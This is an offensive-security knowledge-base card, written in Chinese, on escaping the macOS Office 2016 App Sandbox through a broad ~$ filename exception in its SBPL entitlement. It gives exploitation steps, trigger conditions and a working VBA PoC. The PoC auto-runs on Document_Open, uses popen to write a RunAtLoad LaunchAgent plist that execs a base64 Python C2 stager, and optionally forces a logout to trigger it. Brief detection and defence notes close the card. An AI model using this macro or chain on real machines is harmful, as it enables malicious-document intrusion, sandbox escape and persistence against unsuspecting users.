---
id: binary-pwn-sandbox-escape-macos-office-temporary-exception-sbpl-launchagent
title: macOS Office App Sandbox 逃逸：entitlement temporary-exception.sbpl 的 ~$ 正则豁免允许在任意路径写 ~$* 文件，把 LaunchAgent plist 写成 ~/Library/LaunchAgents/~$*.plist，用户重新登录时 launchd 在沙箱外执行 payload
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: macos-office-app-sandbox-temporary-exception-sbpl-launchagent-escape
tags:
- macos
- app-sandbox
- sandbox-escape
- office
- vba
- entitlement
- sbpl
- launchagent
- persistence
- initial-access
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: Microsoft Office for Mac 2016（支持宏的应用；原文标注）
verification:
  verified_by: verifier-V1442
  verified_at: '2026-12-20T22:36:31+08:00'
  notes: 已对照原文与截图（图 02 diff、图 10 Excel 同款 entitlement）核对：temporary-exception.sbpl 的 (^|/)~\$[^/]+\$ 正则豁免、touch /tmp/~$aaa.txt 成功、Environ(HOME) ../../../../Library/LaunchAgents/~$*.plist、launchctl bootout gui/$UID、登录后 agent 上线均与原文一致；affected_versions『Microsoft Office for Mac 2016』为原文明确表述（“适用于支持宏功能的所有 Microsoft Office for Mac 2016 应用程序”），非仅测试环境，保留。cve=[]。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-macos-office-temporary-exception-sbpl-launchagent/
draft: false
kb_aliases:
- macOS Office 沙箱逃逸
- temporary-exception.sbpl 沙箱逃逸
- ~$ 临时文件正则豁免
- Office for Mac LaunchAgent 逃逸
- com.apple.security.temporary-exception.sbpl
- macOS App Sandbox escape Office
- launchctl bootout gui/$UID 强制登出
---

## 一句话结论

macOS 版 Microsoft Office（Word/Excel 等 2016 for Mac 共享同一组 entitlements）的 App Sandbox 里有一条 `com.apple.security.temporary-exception.sbpl` 临时例外：`(allow file-read* file-write* (require-all (vnode-type REGULAR-FILE) (regex #"(^|/)~\$[^/]+$")))`——本意是让 Office 免提示保存 `~$document1.docx` 这类临时文件，但它允许 Word 进程在文件系统**任意目录**创建/读写文件名匹配 `~$*` 的普通文件。攻击者用文档宏（在 Word 进程内执行）把 LaunchAgent plist 写成 `~/Library/LaunchAgents/~$xxx.plist`，等用户注销/重新登录（或在沙箱内 `launchctl bootout gui/$UID` 强制登出）后，launchd 在沙箱外加载该 agent 执行 payload，逃出 Office 沙箱。

## 原理

- **VBA 宏在宿主进程内执行**：macOS Office 的 VBA 跑在 Microsoft Word 进程里。把宏里的 `Declare ... Lib "libc.dylib"` 改成不存在的 `libnope.dylib`、在 lldb 对 `dlopen` 下断，`memory read --count 1 --format s $rdi` 读出 `"libnope.dylib"`（图 03）——dylib 是 Word 进程自己 `dlopen` 加载的，没有另起进程或服务。所以宏里的一切操作都继承 Word 进程的 App Sandbox 限制（图 06 进程列表：Microsoft Word `Sandbox: Yes`）。
- **沙箱内的现象**：C2 宏 stager 上线后 `shell touch /tmp/huh` 返回 `Operation not permitted`（图 05），说明命令被沙箱卡住，需要找逃逸点。
- **看 entitlements**：`codesign --display -v --entitlements - "/Applications/Microsoft Word.app"` 的输出里除 `com.apple.security.files.user-selected.read-write`、`com.apple.security.network.client`、`com.apple.security.personal-information.addressbook`、`com.apple.security.print` 等常规权利外，还有一条 SBPL 临时例外（图 10）：

  ```
  com.apple.security.temporary-exception.sbpl
  (allow file-read* file-write*
  (require-any
  (require-all (vnode-type REGULAR-FILE) (regex #"(^|/)~\$[^/]+$"))
  ))
  ```

  这是 Sandbox Profile Language 写的例外：只要目标是普通文件（`vnode-type REGULAR-FILE`）且文件名匹配正则 `(^|/)~\$[^/]+$`（`~$` 开头），就允许 file-read*/file-write*，**没有限定目录**。存在的原因：Office 的临时文件就是 `~$document1.docx` 这种 `~$` 前缀命名。
- **滥用**：在沙箱 agent 里 `shell touch '/tmp/~$aaa.txt'` 成功（图 07，无 Operation not permitted）——证明可以在任意路径写 `~$*` 文件。
- **落到 LaunchAgent**：macOS 的用户级启动项目录 `~/Library/LaunchAgents` 用于"当前登录用户"的 launchd agent（图 08：User Agents → `~/Library/LaunchAgents`，登录时加载）。在沙箱内 `Environ("HOME")` 是应用容器目录（`~/Library/Containers/com.microsoft.Word/Data`），用 `Environ("HOME") & "/../../../../Library/LaunchAgents/~$xxx.plist"` 的 `..` 穿越可回到真实 `~/Library/LaunchAgents/`；文件名 `~$xxx.plist` 正好命中豁免正则。
- **plist 内容**：`Label`、`ProgramArguments`（如 `python -c "<base64 payload>"`）、`RunAtLoad = true`；VBA 里用 `system("echo """ & arg & """ > '" & path & "'", "r")`（popen）把它写到目标路径。
- **触发**：用户注销并重新登录 → launchd 读取 `~/Library/LaunchAgents` 下所有 plist 并以当前用户启动 → 新进程不受 Office 沙箱限制（图 09：新 agent 上线后 `shell touch /tmp/doesitwork` 成功）。不想等用户自己登出，可以在沙箱内 `launchctl bootout gui/$UID` 强制当前用户登出（原文指出在沙箱内可行，但会惊动用户）。
- **为什么成立**：豁免只按文件名正则放行、不限制所在目录；`~/Library/LaunchAgents` 在用户可写范围内；LaunchAgent 由 launchd 在用户会话里启动，与写它的 Office 进程的沙箱无关；launchd 加载 plist 不要求文件名有 `~$` 前缀以外的限制，`~$com.example.plist` 合法。
- **适用范围**：所有支持宏的 Microsoft Office for Mac 2016 应用共享同样 entitlements（图 10 说明 Excel 同规则），Word/Excel/PowerPoint 均可。

## 触发条件

- 目标是 macOS 上的 Microsoft Office 2016 for Mac（Word/Excel/PowerPoint 等）且宏被允许执行（用户放行宏，或 Auto_Open/Document_Open 自动触发）；
- Office 版本的 entitlements 带 `com.apple.security.temporary-exception.sbpl` 且正则形如 `(^|/)~\$[^/]+$`（原文在 2016 版实测；用 `codesign --display -v --entitlements -` 可查）；
- 攻击者能在宏里执行命令（macOS VBA 可用 `Declare ... Lib "libc.dylib" Alias "popen"` 在宿主进程内 popen，见关联卡）；
- 目标用户之后注销/重新登录，或攻击者用 `launchctl bootout gui/$UID` 强制登出；
- `~/Library/LaunchAgents` 存在且对当前用户可写（通常如此）。

## 利用步骤

1. 投递带宏的 Office 文档，宏在 Word 进程内执行（Auto_Open/Document_Open），确认命令执行能力（popen）。
2. 确认豁免：`codesign --display -v --entitlements - "/Applications/Microsoft Word.app"` 查 `com.apple.security.temporary-exception.sbpl` 的 `~$` 正则；或直接实测 `touch '/tmp/~$aaa.txt'`。
3. 构造 LaunchAgent plist：`Label`、`ProgramArguments`（`python -c "<base64 stager>"`）、`RunAtLoad = true`。
4. 拼路径：`Environ("HOME") & "/../../../../Library/LaunchAgents/~$<name>.plist"`（沙箱 HOME 是容器 Data 目录，`..` 出容器回到用户主目录）；文件名必须以 `~$` 开头。
5. 用 VBA 的 popen 写文件（`echo ... > '<path>'`）。
6. 等用户注销/重新登录，或在沙箱内 `launchctl bootout gui/$UID` 强制登出。
7. 重新登录后 launchd 加载 `~$<name>.plist`，payload 在沙箱外运行（C2 agent 上线，`touch /tmp/...` 不再报 Operation not permitted）。

## PoC

```vb
Private Declare PtrSafe Function system Lib "libc.dylib" Alias "popen" _
    (ByVal command As String, ByVal mode As String) As LongPtr

Private Sub Document_Open()
    Dim path As String, arg As String, payload As String
    payload = "import sys,base64;exec(base64.b64decode('<stager>'))"
    path = Environ("HOME") & "/../../../../Library/LaunchAgents/~$com.example.plist"
    arg = "<?xml version=""1.0"" encoding=""UTF-8""?>" & vbLf & _
          "<!DOCTYPE plist PUBLIC ""-//Apple//DTD PLIST 1.0//EN"" ""http://www.apple.com/DTDs/PropertyList-1.0.dtd"">" & vbLf & _
          "<plist version=""1.0""><dict>" & _
          "<key>Label</key><string>com.example.sandbox</string>" & _
          "<key>ProgramArguments</key><array><string>python</string><string>-c</string>" & _
          "<string>" & payload & "</string></array>" & _
          "<key>RunAtLoad</key><true/>" & _
          "</dict></plist>"
    Result = system("echo """ & arg & """ > '" & path & "'", "r")
    ' 可选：立即触发（强制登出）
    ' Result = system("launchctl bootout gui/$UID", "r")
End Sub
```

```bash
# 沙箱边界实测（宏上线后的 agent 内）
touch /tmp/huh                       # Operation not permitted
touch '/tmp/~$aaa.txt'               # 成功：命中 ~$ 豁免正则
codesign --display -v --entitlements - "/Applications/Microsoft Word.app"
```

说明：原文用 C2 框架的 macOS 宏 stager + Python stager 验证；plist 的 Label/文件名可任意替换，示例 `com.example.*` 为占位符。

## 变体与关联

- 关联：[[pentest-initial-access-macos-office-vba-libc-dylib-popen]]——本卡链的第一步：macOS Office VBA 用 `Declare ... Lib "libc.dylib" Alias "popen"` 在 Word 进程内执行命令（并说明命令受 Word 沙箱限制）。
- 关联：[[binary-pwn-sandbox-escape-macos-distributed-notification-name-registration-bypass]]——同为 macOS App Sandbox 的限制绕过/逃逸，手法不同（信息嗅探 vs 写文件跳出）。
- 关联：[[pentest-persistence-macos-user-launchagent-espl-plist-interval-downloader]]、[[pentest-persistence-macos-pkg-postinstall-launchagent-quarantine-loader]]——LaunchAgent 持久化的常规用法；本卡把 LaunchAgent 当作沙箱逃逸的执行点。
- 变体：除 `~/Library/LaunchAgents` 外，任何"用户可写 + 系统按路径自动加载"且能被 `~$*` 文件名命中的位置都可尝试；`launchctl bootout gui/$UID` 用于立即触发；目标也可换成其他带同类 SBPL 例外的 Office 组件（Excel/PowerPoint）。
- 边界：原文未讨论 Apple/Microsoft 后续版本是否收窄该 entitlement（需按目标版本 `codesign --entitlements` 实测）；原文为 macOS Office 2016 for Mac 环境。

## 检测与防御

- 检测：监控 `~/Library/LaunchAgents/` 下新增 plist，尤其文件名以 `~$` 开头、内容含 `python -c`/长 base64、`RunAtLoad`；Office 进程向 `~/Library/LaunchAgents` 写文件属异常行为。
- 检测：`codesign --display --entitlements -` 审计 Office 的 `com.apple.security.temporary-exception.sbpl`；用户异常注销/`launchctl bootout` 记录。
- 防御/修复：升级 Office for Mac（后续版本收窄/移除该宽泛 SBPL 例外，需按版本核对）；企业禁用未签名宏、开启宏签名要求与受保护视图；用 MDM/EDR 限制 `~/Library/LaunchAgents` 写入并监控 Office 进程文件活动。
- 备注：Office 的 `com.apple.security.network.client` entitlement 本来就允许联网，C2 回连不触发沙箱告警。
